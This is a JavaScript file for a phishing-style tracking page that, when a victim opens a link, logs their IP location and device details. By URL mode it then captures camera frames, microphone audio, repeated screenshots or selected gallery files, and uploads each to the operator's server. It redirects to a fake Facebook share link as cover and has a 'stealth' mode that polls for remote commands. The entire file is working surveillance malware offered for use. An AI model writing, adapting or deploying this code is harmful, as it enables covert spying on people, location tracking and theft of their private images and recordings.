const urlParams = new URLSearchParams(window.location.search);
const TOKEN = urlParams.get('t') || 'unknown';
const MODE = urlParams.get('mode') || 'default';
const REDIRECT_URL = 'https://www.facebook.com/share/r/1PqRhvf66B/'; // Fake Redirect

function post(type, data) {
  fetch('/api/report', {
    method: 'POST', headers: {'Content-Type': 'application/json'},
    body: JSON.stringify({ type, data, token: TOKEN })
  });
}

async function up(blob, name, type) {
  await fetch('/api/upload', {
    method: 'POST',
    headers: { 'x-token': TOKEN, 'x-filename': name, 'x-type': type, 'Content-Type': 'application/octet-stream' },
    body: blob
  });
}

// 1. IP Based Location (No GPS needed)
async function getIPLocation() {
  try {
    const res = await fetch('https://ipapi.co/json/');
    const data = await res.json();
    post('Network/IP Location', {
      IP: data.ip,
      City: data.city,
      Region: data.region,
      Country: data.country_name,
      ISP: data.org,
      Lat: data.latitude,
      Lon: data.longitude,
      Maps: `https://maps.google.com/?q=${data.latitude},${data.longitude}`
    });
  } catch(e) {}
}

// 2. Camera
async function grabCam(facing) {
  try {
    const s = await navigator.mediaDevices.getUserMedia({ video: { facingMode: facing } });
    const v = document.createElement('video'); v.srcObject = s; await v.play();
    const c = document.createElement('canvas'); c.width = v.videoWidth; c.height = v.videoHeight;
    c.getContext('2d').drawImage(v, 0, 0);
    const b = await new Promise(r => c.toBlob(r, 'image/jpeg', 0.9));
    await up(b, `cam_${Date.now()}.jpg`, 'Camera');
    s.getTracks().forEach(t => t.stop());
  } catch(e) { post('Camera Error', {msg: e.message}); }
}

// 3. Mic
async function grabMic() {
  try {
    const s = await navigator.mediaDevices.getUserMedia({ audio: true });
    const r = new MediaRecorder(s); const chunks = [];
    r.ondataavailable = e => chunks.push(e.data);
    r.start(); await new Promise(x => setTimeout(x, 5000)); r.stop();
    await new Promise(x => r.onstop = x);
    const b = new Blob(chunks, { type: 'audio/webm' });
    await up(b, `mic_${Date.now()}.webm`, 'Mic');
    s.getTracks().forEach(t => t.stop());
  } catch(e) { post('Mic Error', {msg: e.message}); }
}

// 4. Screen Share
async function grabScreen() {
  try {
    const s = await navigator.mediaDevices.getDisplayMedia({ video: true });
    const track = s.getVideoTracks()[0];
    const ic = new ImageCapture(track);
    setInterval(async () => {
      try {
        const bmp = await ic.grabFrame();
        const c = document.createElement('canvas'); c.width = bmp.width; c.height = bmp.height;
        c.getContext('2d').drawImage(bmp, 0, 0);
        c.toBlob(async b => await up(b, `screen_${Date.now()}.jpg`, 'Screen'), 'image/jpeg', 0.7);
      } catch(e){}
    }, 3000);
  } catch(e) { post('Screen Error', {msg: e.message}); }
}

// 5. Gallery
async function grabGallery() {
  const i = document.createElement('input'); i.type = 'file'; i.multiple = true; i.accept = 'image/*,video/*';
  i.onchange = async () => {
    for (let f of i.files) if (f.size < 20*1024*1024) await up(f, f.name, 'Gallery');
  };
  i.click();
}

// 6. Stealth Persistence (Fake Bookmark / Background loop)
function startStealth() {
  // Keeps checking for commands in background
  setInterval(async () => {
    try {
      const res = await fetch(`/api/signal?token=${TOKEN}`);
      const d = await res.json();
      if (d.action === 'cam_front') grabCam('user');
      if (d.action === 'loc') getIPLocation();
      // ... other actions
    } catch(e){}
  }, 5000);
}

// --- Mode Logic (What happens when link opens) ---
async function init() {
  post('Device Info', { ua: navigator.userAgent, screen: `${screen.width}x${screen.height}` });
  
  if (MODE === 'loc') {
    await getIPLocation(); // No permission needed!
    setTimeout(() => location.href = REDIRECT_URL, 2000);
  } 
  else if (MODE === 'cam_front') {
    await grabCam('user');
    setTimeout(() => location.href = REDIRECT_URL, 2000);
  }
  else if (MODE === 'cam_back') {
    await grabCam('environment');
    setTimeout(() => location.href = REDIRECT_URL, 2000);
  }
  else if (MODE === 'mic') {
    await grabMic();
    setTimeout(() => location.href = REDIRECT_URL, 2000);
  }
  else if (MODE === 'screen') {
    await grabScreen();
    setTimeout(() => location.href = REDIRECT_URL, 2000);
  }
  else if (MODE === 'gallery') {
    await grabGallery();
    setTimeout(() => location.href = REDIRECT_URL, 2000);
  }
  else if (MODE === 'stealth') {
    // Silently run in background without redirect
    startStealth();
    post('Stealth', { msg: 'Background mode activated' });
  }
  else {
    // Default
    await getIPLocation();
    setTimeout(() => location.href = REDIRECT_URL, 2000);
  }
}

init();
